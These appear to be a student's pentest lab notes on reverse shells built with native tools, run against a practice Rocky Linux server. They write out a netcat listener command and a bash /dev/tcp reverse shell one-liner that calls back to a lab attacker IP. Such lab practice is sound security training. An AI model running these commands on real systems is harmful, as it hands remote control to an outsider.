# Overview

"A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.<br>

In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited systems"

***

# Bash Reverse Shell on Linux
1. Log in to sec335-rocky(10.0.17.200) from Kali
2. On Kali create a nc listener on 4449/tcp -> `nc -lvp 4449`
3. On Rocky Use a native bash reverse shell to connect back to your listener -> `/bin/bash -i >& /dev/tcp/10.0.17.41/4449 0>&1`
    * `ls`<br>
